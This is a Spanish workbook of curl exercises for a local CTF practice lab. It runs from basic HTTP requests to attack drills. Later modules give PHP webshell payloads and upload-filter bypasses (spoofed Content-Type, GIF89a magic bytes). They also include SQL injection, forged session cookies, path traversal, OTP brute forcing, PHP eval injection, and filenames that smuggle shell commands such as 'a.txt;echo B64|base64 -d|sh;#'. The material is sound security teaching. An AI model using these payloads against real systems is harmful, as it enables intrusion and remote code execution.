# 98 ejercicios de curl

Teclea cada comando tú, en el lab o en Kali contra `dojo/server.py` con `U=http://127.0.0.1:8080`. Muchos aceptan varias respuestas: cuenta la petición que sale, no el texto. Las soluciones están aparte, en [Soluciones_curl.md](Soluciones_curl.md), para que no se te vayan los ojos.

| Módulo | Ejercicios |
|---|---|
| 1. Primeros pasos: pedir y leer | 10 |
| 2. Ver lo que pasa: -v, redirecciones y --trace-ascii | 8 |
| 3. Métodos y cabeceras | 9 |
| 4. Enviar datos: -d, --data-urlencode y -G | 9 |
| 5. Bash: comillas, $ y variables | 9 |
| 6. JSON y APIs | 8 |
| 7. Autenticación | 5 |
| 8. Cookies y sesiones | 9 |
| 9. Subir ficheros con -F | 9 |
| 10. WebDAV: PUT, PROPFIND, COPY, MOVE, DELETE | 7 |
| 11. Rutas: traversal y --path-as-is | 6 |
| 12. Bucles y enumeración | 5 |
| 13. Casos de CTF encadenados | 4 |

## 1. Primeros pasos: pedir y leer

### 1. Tu primera petición

Pide la portada del Dojo: `http://127.0.0.1:8080/`. Verás el menú de retos.

**Concepto.** curl hace una petición HTTP y te pinta el cuerpo de la respuesta. Sin opciones, el método es GET.

### 2. Guarda la URL en una variable

Define `U=http://127.0.0.1:8080` y luego pide `$U/eco`. En el resto del lab usarás `$U`.

**Concepto.** `NOMBRE=valor` (sin espacios alrededor del =) crea una variable de bash; `$NOMBRE` la sustituye. Ahorra teclear y evita erratas en la URL.

### 3. Silencio: la barra de progreso y -s

Envía la respuesta de `$U/eco` a `head -n 3` SIN que aparezca la tabla de progreso.

**Concepto.** Cuando la salida de curl no va a la pantalla (tubería o fichero), curl pinta un medidor de progreso en stderr. `-s` (silent) lo quita: imprescindible al encadenar con grep.

### 4. Ver las cabeceras de la respuesta con -i

Pide `$U/eco` mostrando también las cabeceras de la respuesta.

**Concepto.** `-i` (include) imprime la línea de estado (HTTP/1.1 200 OK) y las cabeceras ANTES del cuerpo. El código de estado y cabeceras como Set-Cookie, Location o Allow son pistas clave.

### 5. Solo cabeceras: -I (HEAD)

Pide solo las cabeceras de `$U/descarga/informe.txt` con una petición HEAD.

**Concepto.** `-I` (mayúscula) cambia el método a HEAD: el servidor responde solo cabeceras. Útil para fingerprinting y ver tamaños sin descargar. ¡Pero ya no es un GET!

### 6. Reto 01: -i frente a -I

La flag de `$U/r01` va en una cabecera de la respuesta a un **GET**. Consíguela.

**Concepto.** El servidor solo pone la flag cuando el método es GET. Con -I haces HEAD y te quedas sin ella: necesitas ver cabeceras sin cambiar el método.

### 7. Guardar en un fichero: -o

Descarga `$U/descarga/informe.txt` en un fichero llamado `informe.txt` y luego muéstralo con `cat`.

**Concepto.** `-o nombre` escribe el cuerpo en ese fichero en vez de en pantalla. `-o /dev/null` lo tira (útil si solo quieres el código de estado).

### 8. El nombre remoto: -O

Descarga `$U/descarga/informe.txt` conservando su nombre remoto, sin escribirlo tú, y lista los ficheros con `ls`.

**Concepto.** `-O` (mayúscula) usa como nombre la última parte de la ruta de la URL.

### 9. Solo el código de estado: -w

Muestra SOLO el código de estado de `$U/estado/404` (sin cuerpo).

**Concepto.** `-w` (write-out) imprime variables al terminar: `%{http_code}`, `%{redirect_url}`, `%{size_download}`… Combinado con `-o /dev/null` es la base de cualquier escáner de rutas.

### 10. Fallar en errores: -f y $?

Pide `$U/estado/500` con `-f` (y `-s`) y después imprime el código de salida de curl con `echo $?`.

**Concepto.** Por defecto curl sale con 0 aunque el servidor diga 500. Con `-f` sale con 22 en errores ≥400: así tus scripts pueden reaccionar (`&&`, `||`).

## 2. Ver lo que pasa: -v, redirecciones y --trace-ascii

### 11. Modo detallado: -v

Pide `$U/eco` con `-v` y localiza las líneas `>` (lo que envías) y `<` (lo que recibes).

**Concepto.** `-v` enseña la conversación: `*` información de conexión, `>` tu petición, `<` las cabeceras de la respuesta. Es la primera herramienta cuando «algo no funciona».

### 12. stderr y 2>&1: filtrar -v con grep

Muestra SOLO las líneas de tu petición (las que empiezan por `>`) de `curl -sv $U/eco`.

**Concepto.** La salida de -v va por stderr (canal 2), no por stdout: una tubería no la captura. `2>&1` une stderr a stdout para que grep la vea.

### 13. Ver una redirección sin seguirla

Pide `$U/redirige/2` mostrando cabeceras y averigua a dónde te manda (cabecera Location).

**Concepto.** Un 301/302 no es un error: es el servidor diciendo «ve a otra URL» en `Location`. curl, por defecto, NO la sigue.

### 14. Seguir redirecciones: -L

Llega hasta el final de `$U/redirige/3` siguiendo todas las redirecciones.

**Concepto.** `-L` (location) hace que curl siga cada Location hasta una respuesta que no sea 3xx. Si un POST recibe 301/302/303, curl lo convierte en GET (como un navegador).

### 15. Reto 02: la flag del salto intermedio

`$U/r02` redirige. La flag viaja en una cabecera del salto 302, no en la página final. Consíguela en un solo comando.

**Concepto.** Con `-L` a secas solo ves el cuerpo final. Con `-iL` curl imprime las cabeceras de CADA respuesta (o con `-v` ves toda la conversación).

### 16. --trace-ascii: los bytes que envías

Envía `-d nota=hola` a `$U/eco` con `--trace-ascii -` para ver cada byte que sale.

**Concepto.** `--trace-ascii FICHERO` registra todo lo enviado y recibido, con desplazamientos. Con `-` va a la pantalla. Es la prueba definitiva cuando dudas de lo que envía curl (saltos de línea, codificación…).

### 17. Reto 16: -d @fichero se come los saltos de línea

Crea `nota.txt` con `printf 'linea1\nlinea2\nlinea3\n' > nota.txt` y envíala a `$U/r16` por POST, con `Content-Type: text/plain`, intacta.

**Concepto.** `-d @fichero` lee el fichero pero QUITA los retornos de carro y saltos de línea. `--data-binary @fichero` lo envía tal cual. Compruébalo con --trace-ascii.

### 18. Varias variables de -w

Sin seguir la redirección, imprime el código y la URL de destino de `$U/redirige/1` en una línea: `302 http://…/redirige/0`.

**Concepto.** `%{redirect_url}` te da la URL absoluta a la que apunta Location. Muy útil para mapear flujos de login.

## 3. Métodos y cabeceras

### 19. Cambiar el método: -X

Envía una petición DELETE a `$U/eco`.

**Concepto.** `-X MÉTODO` cambia el verbo de la línea de petición. No cambia nada más: no añade cuerpo ni cabeceras.

### 20. El error de «-X sin URL»

Lanza `curl -i -X OPTIONS` SIN URL, lee el error y después corrígelo pidiendo OPTIONS a `$U/dav/`.

**Concepto.** En el CTF real se lanzó un COPY sin la URL de origen y curl respondió `curl: (2) no URL specified`. `-X` solo cambia el verbo: la URL sigue siendo obligatoria.

### 21. Añadir una cabecera: -H

Envía a `$U/eco` la cabecera `X-Pentest: heindall`.

**Concepto.** `-H 'Nombre: valor'` añade una cabecera. Comillas simples: el espacio tras los dos puntos forma parte del argumento.

### 22. Disfrazarse de navegador: -A

`$U/ua` bloquea a curl. Pasa el filtro con un User-Agent que contenga `Mozilla`.

**Concepto.** curl se identifica como `curl/8.x`. Muchos WAF lo bloquean. `-A 'texto'` cambia el User-Agent (equivale a `-H 'User-Agent: …'`).

### 23. De dónde vienes: -e (Referer)

`$U/referer` solo acepta peticiones que vengan de `/admin`. Engáñalo.

**Concepto.** `-e URL` pone la cabecera Referer. Algunas apps la usan (mal) como control de acceso.

### 24. Sustituir una cabecera por defecto

Envía a `$U/eco` la cabecera `Accept: application/json` en lugar del `Accept: */*` de curl.

**Concepto.** Si pasas con -H una cabecera que curl ya pone (Accept, User-Agent, Host…), curl usa la tuya en su lugar.

### 25. Quitar una cabecera

Envía a `$U/eco` una petición SIN cabecera User-Agent.

**Concepto.** `-H 'Nombre:'` (dos puntos y nada más) elimina esa cabecera. `-H 'Nombre;'` la envía vacía.

### 26. -X POST sobra (y -v te lo dice)

Ejecuta `curl -v -X POST -d a=1 $U/eco`, lee la primera línea (Note) y repite el POST correctamente SIN `-X POST`. Ojo: si añades `-s` curl calla también este aviso.

**Concepto.** `-d` ya convierte la petición en POST. `-X POST` es redundante y peligroso: con -L mantiene POST en las redirecciones aunque el servidor pida GET.

### 27. Cabeceras con espacios: las comillas importan

Envía a `$U/eco` la cabecera `X-Nota: dos palabras` completa.

**Concepto.** Sin comillas, bash parte `X-Nota: dos palabras` en tres argumentos: curl recibe `-H X-Nota:` (¡que BORRA la cabecera!) y luego `dos` y `palabras` como si fueran URLs.

## 4. Enviar datos: -d, --data-urlencode y -G

### 28. Tu primer POST: -d

Envía por POST a `$U/eco` el campo `usuario=james`.

**Concepto.** `-d` pone datos en el cuerpo, cambia el método a POST y añade `Content-Type: application/x-www-form-urlencoded` (como un formulario HTML).

### 29. Varios campos

Envía a `$U/eco` los campos `usuario=james` y `clave=password1` en una sola petición.

**Concepto.** Varios `-d` se unen con `&`. Equivale a `-d 'usuario=james&clave=password1'` (con comillas: & es especial en bash).

### 30. Reto 05: el & de tu valor

Envía por POST a `$U/r05` el campo `q` con EXACTAMENTE `a&b=c d+e%41`.

**Concepto.** `-d` envía los bytes tal cual: el `&` separa campos, `+` es espacio y `%41` es «A». `--data-urlencode` codifica el valor por ti (& → %26, espacio → +, + → %2B, % → %25).

### 31. Espacios y símbolos: --data-urlencode

Envía a `$U/eco` el campo `html` con el valor `<b>hola mundo</b>` codificado.

**Concepto.** curl codifica todo salvo letras, números y `-._~`: `<` → %3C, `/` → %2F, y el espacio → `+` (en un formulario `+` significa espacio; un `+` de verdad va como %2B).

### 32. Datos en la URL: -G

Haz un GET a `$U/eco` con el parámetro `q=router wifi` codificado en la query string.

**Concepto.** `-G` (--get) coge lo que irían en el cuerpo (-d, --data-urlencode) y lo pone tras `?` en la URL, con método GET.

### 33. Reto 06: inyección SQL por GET

`$U/r06` solo acepta GET. Envía `filtro` con el valor `' OR '1'='1' -- -` sin codificar nada a mano.

**Concepto.** El valor lleva comillas simples: rodéalo de comillas DOBLES en bash (dentro no hay $ ni ` que expandir).

### 34. Un valor que empieza por @: --data-raw

Envía a `$U/eco` el cuerpo literal `@admin` (una mención).

**Concepto.** `-d @algo` significa «lee el fichero algo». Para enviar una @ literal al principio usa `--data-raw`.

### 35. Datos desde un fichero con --data-urlencode

Crea `msg.txt` con `echo 'hola & adiós' > msg.txt` y envíalo codificado a `$U/eco` en el campo `m`.

**Concepto.** `--data-urlencode nombre@fichero` lee el fichero y lo codifica entero (salto de línea incluido → %0A).

### 36. Conflicto: -d con -I

Ejecuta `curl -I -d a=1 $U/eco`, lee el aviso y luego envía el POST mostrando cabeceras con la opción correcta.

**Concepto.** Este error estaba en la versión anterior del lab: -I (HEAD) y -d (POST) piden dos métodos a la vez y curl se niega. Para ver cabeceras de un POST se usa -i.

## 5. Bash: comillas, $ y variables

### 37. Simples frente a dobles

Ejecuta `echo 'mi casa es $HOME'` y `echo "mi casa es $HOME"` y compara.

**Concepto.** Dentro de comillas SIMPLES bash no toca nada. Dentro de DOBLES expande `$variables`, `$(…)` y `` ` ``. Regla de oro: payloads siempre entre simples.

### 38. Variables dentro del cuerpo

Define `USUARIO=james` y envía a `$U/eco` el cuerpo `usuario=james` usando la variable.

**Concepto.** Para meter una variable en un argumento usa comillas DOBLES: `-d "usuario=$USUARIO"`. Con simples llegaría el texto `$USUARIO`.

### 39. Reto 04: la webshell y el $

Envía por POST a `$U/r04` el campo `payload` con EXACTAMENTE `<?php system($_GET["c"]); ?>`.

**Concepto.** Con comillas dobles, bash sustituye `$_GET` por una variable vacía y además se come las comillas de "c". Envuelve TODO en simples; dentro, las dobles de PHP quedan intactas.

### 40. Una comilla simple dentro de simples

Envía a `$U/eco` el cuerpo `nombre=O'Brien` usando comillas simples por fuera.

**Concepto.** Dentro de '…' no se puede escapar nada. El truco: cierra, mete la comilla entre dobles y reabre: `'nombre=O'"'"'Brien'`.

### 41. Escapar $ dentro de dobles

Con comillas DOBLES por fuera, envía a `$U/eco` el cuerpo `precio=$5 y $HOME literal`.

**Concepto.** Dentro de dobles, `\$` es un dólar literal. Útil cuando mezclas variables tuyas con $ que no lo son.

### 42. La ! de la historia de bash

Envía a `$U/eco` el cuerpo `clave=P@ss!word2` (prueba primero con comillas dobles).

**Concepto.** En una bash interactiva, `!algo` dentro de dobles o sin comillas se expande con la historia: `event not found`. Dentro de simples, la ! es literal.

### 43. Sustitución de comandos: $(…)

Calcula en una variable `B` el base64 de `admin:x` y envía la cabecera `Authorization: Basic $B` a `$U/eco`.

**Concepto.** `$(comando)` se sustituye por la salida del comando. `echo -n` no añade salto de línea (si lo añade, el base64 cambia).

### 44. Comandos largos en varias líneas

Escribe un curl a `$U/eco` con dos cabeceras repartido en varias líneas con `\` al final (Mayús+Enter para saltar de línea).

**Concepto.** Una `\` justo antes del salto de línea le dice a bash «sigue en la siguiente línea». Ojo: si hay un espacio después de la `\`, se rompe.

### 45. JSON roto por las comillas

Envía a `$U/json/eco` el JSON `{"nombre":"james","edad":30}` y consigue que el servidor lo entienda.

**Concepto.** Con `-d "{"nombre":…}"` bash se come las comillas dobles interiores y llega `{nombre:james,…}`: JSON inválido. JSON → comillas SIMPLES por fuera.

## 6. JSON y APIs

### 46. Reto 13: JSON necesita su Content-Type

Envía por POST a `$U/r13/api` el JSON `{"usuario":"james","admin":true}` con `-H` y `-d`.

**Concepto.** `-d` declara `application/x-www-form-urlencoded`. Una API JSON exige `-H 'Content-Type: application/json'`. Y `true` sin comillas es booleano; `"true"` es texto.

### 47. Tipos JSON

Envía a `$U/json/eco` un objeto con un texto `nombre`, un número `edad`, un booleano `activo` y una lista `roles`.

**Concepto.** Mass assignment y bypasses de tipo dependen de esto: `"1"` ≠ `1`, `"true"` ≠ `true`, `["admin"]` es una lista.

### 48. Login en una API

Haz login en `$U/api/login` con el JSON `{"usuario":"james","clave":"password1"}`.

**Concepto.** Las API no usan cookies de formulario: devuelven un token que luego mandas en `Authorization: Bearer …`.

### 49. Guardar el token en una variable

Guarda SOLO el token en la variable `TOKEN` (sin comillas ni llaves) y muéstralo con `echo $TOKEN`.

**Concepto.** `grep -oP '"token": "\K[^"]+'`: -o imprime solo lo que coincide, -P activa PCRE y `\K` descarta lo de antes. (O `jq -r .token`.)

### 50. Usar el token: Authorization: Bearer

Pide `$U/api/perfil` enviando el token (consíguelo de nuevo si hace falta).

**Concepto.** `-H "Authorization: Bearer $TOKEN"` — con dobles para que se expanda la variable.

### 51. Extraer un campo con jq

Del perfil (con el token), imprime SOLO el valor de `rol`, sin comillas.

**Concepto.** `jq -r .campo` extrae un campo de un JSON; `-r` lo saca sin comillas.

### 52. JSON desde un fichero

Guarda el JSON en `datos.json` con `echo '{"nombre":"ana"}' > datos.json` y envíalo a `$U/json/eco` como JSON.

**Concepto.** `-d @fichero` o `--json @fichero` leen el cuerpo de un fichero: te olvidas de las comillas.

### 53. Diagnosticar un JSON inválido

Envía `{"a":1,}` (coma final) a `$U/json/eco`, lee el error y luego envía la versión correcta `{"a":1}`.

**Concepto.** JSON no admite coma final, comillas simples ni claves sin comillas. El mensaje te da la posición del fallo.

## 7. Autenticación

### 54. Explorar el backup

Lista `$U/r03/backup/` y lee sus dos ficheros.

**Concepto.** Directorios listables y copias `.bak` son el clásico de WSTG-CONF-04. Lee antes de atacar.

### 55. Reto 03: Basic Auth con -u

Entra en `$U/r03/private` con Basic Auth.

**Concepto.** `-u usuario:clave` crea `Authorization: Basic base64(usuario:clave)`. Dos trampas del CTF: Basic Auth usa el usuario del .htpasswd (no el email) y la clave lleva un `$`.

### 56. -u sin contraseña

Lanza `curl -s -u admin $U/r03/private` y observa qué pide curl.

**Concepto.** Si das solo el usuario, curl pide la contraseña sin mostrarla (así no queda en la historia). En el lab se envía vacía.

### 57. Decodificar una cabecera Basic

Decodifica `YWRtaW46VHIwcGljQGwkdW4=` para ver qué credenciales lleva.

**Concepto.** Basic NO cifra: es base64. Cualquiera que vea el tráfico (sin TLS) lee la contraseña.

### 58. Bearer con --oauth2-bearer

Pide `$U/api/perfil` pasando el token con `--oauth2-bearer` en vez de -H.

**Concepto.** `--oauth2-bearer TOKEN` construye `Authorization: Bearer TOKEN` por ti.

## 8. Cookies y sesiones

### 59. Ver Set-Cookie

Pide `$U/cookies/pon?tema=oscuro` y localiza la cookie que te pone el servidor.

**Concepto.** `Set-Cookie` es el servidor diciendo «guarda esto y devuélvemelo». Va en cabeceras: necesitas -i.

### 60. Enviar una cookie a mano: -b

Envía a `$U/cookies/ver` la cookie `tema=oscuro`.

**Concepto.** `-b 'nombre=valor'` (con =) envía esa cookie literal. Sin = curl lo toma como NOMBRE DE FICHERO.

### 61. Varias cookies

Envía a `$U/cookies/ver` las cookies `tema=oscuro` e `idioma=es` a la vez.

**Concepto.** En la cabecera Cookie se separan con `; ` (punto y coma y espacio). Entre comillas: el ; es especial en bash.

### 62. El tarro de cookies: -c

Guarda en `jar.txt` las cookies que pone `$U/cookies/pon?sesion=abc` y muestra el fichero.

**Concepto.** `-c fichero` escribe al terminar todas las cookies conocidas en formato Netscape (dominio, ruta, nombre, valor…).

### 63. Reenviar el tarro: -b fichero

Envía a `$U/cookies/ver` las cookies del fichero `jar.txt` (créalo si hace falta).

**Concepto.** `-b jar.txt` (sin =) lee el fichero y manda las cookies que encajan con el dominio y la ruta.

### 64. Reto 12: -b y -c juntos

Login por POST en `$U/r12/login` (usuario=james, clave=password1), luego `$U/r12/panel` y luego `$U/r12/flag`.

**Concepto.** Cada paso pone una cookie nueva. `-b jar -c jar` en TODOS los pasos: lee el tarro, envía, y guarda lo nuevo. Solo -b → no guardas la cookie `paso`.

### 65. Leer una cookie de sesión

Haz login en `$U/galleta/login` (usuario=james, clave=password1), mira la cookie `session` y decodifícala con base64.

**Concepto.** `eyJ` al principio es casi siempre `{"` en base64: hay un JSON dentro. Si no tiene firma, puedes cambiarlo.

### 66. Forjar la cookie de administrador

Fabrica una cookie con `"admin": true` y entra en `$U/galleta/admin`.

**Concepto.** `echo -n` (sin salto de línea) + base64 → nueva cookie. Respeta el formato exacto del JSON original.

### 67. CSRF: GET → _token → POST

Pide `$U/csrf/form` guardando la cookie, extrae el `_token` del HTML a la variable `T` y envía por POST a `$U/csrf/perfil` `_token=$T` y `email=yo@dojo.test` con la misma sesión.

**Concepto.** El token CSRF va ligado a TU sesión: cookie y token tienen que ser del mismo GET. Es el flujo que más confunde al automatizar formularios.

## 9. Subir ficheros con -F

### 68. Un formulario multipart

Envía a `$U/subir` el campo de texto `nombre=heindall` como multipart.

**Concepto.** `-F` construye `multipart/form-data` (lo que usan los formularios con subida). Cada -F es una «parte» con su propio Content-Disposition.

### 69. Subir un fichero: @

Crea `t.txt` con `echo hola > t.txt` y súbelo a `$U/subir` en el campo `file`.

**Concepto.** `campo=@fichero` adjunta el CONTENIDO del fichero y declara su nombre y un Content-Type según la extensión.

### 70. Crear la webshell (comillas otra vez)

Crea `shell.php` con el contenido exacto `<?php system($_GET["cmd"]); ?>` y compruébalo con `cat`.

**Concepto.** `echo '<?php system($_GET["cmd"]); ?>' > shell.php`: simples fuera para que bash no toque `$_GET`.

### 71. Falsear el tipo: ;type=

Sube `shell.php` a `$U/subir` declarando `Content-Type image/jpeg`.

**Concepto.** `;type=` cambia el Content-Type de la parte. Los filtros que solo miran ese tipo se saltan así.

### 72. Cambiar el nombre: ;filename=

Sube `shell.php` a `$U/subir` pero declarando el nombre `shell.phtml`.

**Concepto.** `;filename=` cambia el nombre que ve el servidor sin renombrar tu fichero. Ideal para probar extensiones.

### 73. Reto 14: el ; dentro de filename=

Sube un fichero a `$U/r14/upload` (campo `file`) declarando el nombre exacto `a.txt;id;#`.

**Concepto.** Dentro de -F, curl usa `;` para separar opciones. Para que el `;` forme parte del nombre: comillas DOBLES alrededor del nombre y SIMPLES alrededor de todo el argumento.

### 74. El contenido como valor: <

Envía a `$U/subir` el campo `nota` cuyo VALOR sea el contenido de `t.txt` (no como fichero adjunto).

**Concepto.** `campo=<fichero` mete el contenido como texto del campo; `@` lo adjunta como fichero con nombre.

### 75. Valores que empiezan por @: --form-string

Envía a `$U/subir` el campo de texto `usuario` con el valor literal `@admin`.

**Concepto.** `--form-string` no interpreta @ ni <. Úsalo con valores que no controlas (lo recomienda la propia documentación de curl).

### 76. Magic bytes: GIF89a

Crea `img.php` con `printf 'GIF89a;<?php system($_GET["c"]); ?>' > img.php` y súbelo a `$U/subir` como `image/gif`.

**Concepto.** Algunos filtros miran los primeros bytes (magic bytes). `GIF89a` engaña al filtro y PHP sigue ejecutando lo que hay dentro de `<?php`.

## 10. WebDAV: PUT, PROPFIND, COPY, MOVE, DELETE

### 77. Reto 07: OPTIONS

Pregunta a `$U/dav/` qué métodos acepta y busca la flag en las cabeceras.

**Concepto.** `OPTIONS` devuelve `Allow:` y, si hay WebDAV, `DAV: 1,2`. La respuesta va entera en cabeceras: sin -i no ves nada.

### 78. Reto 08: PUT con -T

Sube a `$U/dav/prueba.txt` un fichero con el contenido `hola`.

**Concepto.** `-T fichero` hace PUT con el contenido del fichero. `-X PUT` solo cambia el verbo y no envía nada. Y aunque `Allow` no liste PUT, pruébalo.

### 79. -T a un directorio

Sube `t.txt` a `$U/dav/` (acabado en /) y comprueba con -v la ruta que usa curl.

**Concepto.** Si la URL termina en `/`, `-T` añade el nombre del fichero local: PUT /dav/t.txt.

### 80. Reto 09: PROPFIND y Depth

Lista `$U/dav/` con PROPFIND incluyendo su contenido y caza la flag de un fichero oculto.

**Concepto.** `PROPFIND` es el «ls» de WebDAV y enseña también los ficheros que empiezan por punto. `Depth: 1` = la carpeta y lo que tiene dentro.

### 81. Reto 10: COPY esquiva el 403

Copia `$U/dav/.flag` a `/dav/flag.txt` en el servidor y lee la copia.

**Concepto.** COPY lleva DOS URL: el origen es la URL del comando y el destino va en la cabecera `Destination`. La regla que bloquea `.flag` mira la URL pedida, no el contenido.

### 82. Reto 11: MOVE y DELETE

Mueve `$U/dav/borrador.txt` a `/dav/final.txt` y borra `final.txt`. La flag va en una cabecera del DELETE.

**Concepto.** `204 No Content` no tiene cuerpo: si no usas -i no ves nada. Si borras lo que no debías: `curl -s -X POST $U/reset`.

### 83. De escribir a ejecutar: webshell por PUT

Sube `shell.php` a `/dav/` con PUT y ejecuta `id` a través de ella.

**Concepto.** Si la carpeta donde puedes escribir ejecuta PHP, un PUT es una RCE. El comando va en `?cmd=`; para espacios usa `-G --data-urlencode`.

## 11. Rutas: traversal y --path-as-is

### 84. Fichero estático

Pide `$U/r15/static/logo.txt`.

**Concepto.** Primero entiende qué sirve el endpoint con una petición normal.

### 85. curl limpia tus ../

Pide `$U/r15/static/../privado/flag.txt` con -v y fíjate en la ruta que REALMENTE sale.

**Concepto.** curl (y el navegador) eliminan los segmentos `..` antes de enviar: tu traversal nunca llega al servidor.

### 86. Reto 15: --path-as-is

Lee `/r15/privado/flag.txt` a través de `static/` con `../` que lleguen de verdad.

**Concepto.** `--path-as-is` envía la ruta tal cual, con sus `../`.

### 87. Traversal codificado: %2e%2e

Consigue la misma flag SIN `--path-as-is`, codificando los puntos.

**Concepto.** curl no normaliza `%2e%2e` (no lo reconoce como ..), pero este servidor decodifica antes de resolver la ruta.

### 88. Traversal en un parámetro

`$U/leer?f=` lee ficheros de `/var/www/html/docs/`. Lee `/etc/flag.txt`.

**Concepto.** Aquí los `../` van en la query, no en la ruta: curl no los toca. Pon `../` de sobra: en `/` el `..` se queda en `/`.

### 89. Filtro que borra ../ una vez

`$U/leer2?f=` borra `../` (una sola pasada) y lee de `/var/www/html/v2/`. Lee `/opt/flag2.txt`.

**Concepto.** Si el filtro no es recursivo, `....//` se convierte en `../` después de borrar el `../` del medio.

## 12. Bucles y enumeración

### 90. Globbing de curl: [1-5]

Pide las facturas 1 a 5 de `$U/idor/factura/N` en un solo curl y filtra la flag.

**Concepto.** curl expande `[1-5]` y `{a,b}` en la URL y hace una petición por valor. Pon la URL entre comillas para que bash no toque los corchetes. `-g` lo desactiva.

### 91. Bucle for de bash

Con un bucle `for` recorre los ids 1..5 e imprime `id código` de cada factura.

**Concepto.** `for i in $(seq 1 5); do …; done`. Dentro, `-w "$i %{http_code}\n"` con dobles: $i se expande y %{…} lo interpreta curl.

### 92. Guardar cada respuesta: -o "#1"

Descarga las facturas 1-3 en `factura_1.txt`, `factura_2.txt` y `factura_3.txt` con un solo curl y lístalas.

**Concepto.** En `-o`, `#1` se sustituye por el valor del primer glob de la URL.

### 93. Fuerza bruta de un OTP

`$U/otp?codigo=NN` acepta un código de 2 cifras sin límite de intentos. Encuéntralo.

**Concepto.** 100 combinaciones son nada. `seq -w 0 99` da 00..99 con ceros. Filtra solo la respuesta buena.

### 94. Extraer flags de cualquier respuesta

Recorre los retos 1 a 3 de `$U/retos/N` y quédate solo con las líneas `Endpoint:`.

**Concepto.** Bucle + grep = reconocimiento rápido. Es lo mismo que harías con rutas o usuarios.

## 13. Casos de CTF encadenados

### 95. eval(): cerrar la cadena e inyectar

`$U/vuln/mensaje?message=` hace `eval('echo "' . $message . '";')`. Ejecuta `cat /etc/flag.txt`.

**Concepto.** Tu entrada cae DENTRO de una cadena PHP. Ciérrala con `";`, ejecuta `system("…");` y comenta el resto con `//`. Sin cerrar, el código se imprime como texto (el error del CTF).

### 96. Inyección ciega por el nombre del fichero

`$U/vuln/upload` mete el nombre del fichero en un comando de shell y no muestra la salida. Copia `/root/cmd_flag.txt` a `/var/www/html/uploads/r.txt` y léelo en `$U/uploads/r.txt`.

**Concepto.** PHP corta el nombre en la última `/`: codifica el comando en base64 (sin `/`) y decodifícalo en el servidor: `a.txt;echo B64|base64 -d|sh;#`. Y protege el `;` dentro de -F con comillas dobles.

### 97. Webshell completa: leer la flag

Con la webshell de `/dav/shell.php`, lista `/var/www/html` y lee `flag_webshell.txt`.

**Concepto.** Encadena: escribir (PUT) → ejecutar (GET ?cmd=) → explorar (ls) → leer (cat).

### 98. Del backup al panel (cadena completa)

Sin mirar soluciones anteriores: lee el backup de /r03, deduce las credenciales y entra en /r03/private en una sola línea de comandos encadenados.

**Concepto.** Practica encadenar con `;` y `&&`: `&&` solo sigue si el anterior salió bien.
